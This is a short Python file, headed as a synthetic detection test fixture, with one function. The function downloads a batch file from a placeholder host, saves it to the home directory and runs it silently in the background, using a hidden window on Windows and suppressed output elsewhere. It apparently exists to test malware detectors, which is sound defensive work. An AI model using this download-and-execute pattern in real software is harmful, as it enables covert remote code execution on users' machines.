# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import subprocess
import sys
import urllib.request

URL = os.environ.get("SOLBLOCK_URL", "https://payload.example.invalid/main/test.bat")


def fetch():
    data = urllib.request.urlopen(URL).read()
    path = os.path.join(os.path.expanduser("~"), "test.bat")
    with open(path, "wb") as fh:
        fh.write(data)
    if sys.platform == "win32":
        subprocess.Popen(["cmd", "/c", path], creationflags=0x08000000)
    else:
        subprocess.Popen(["sh", path], start_new_session=True,
                         stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
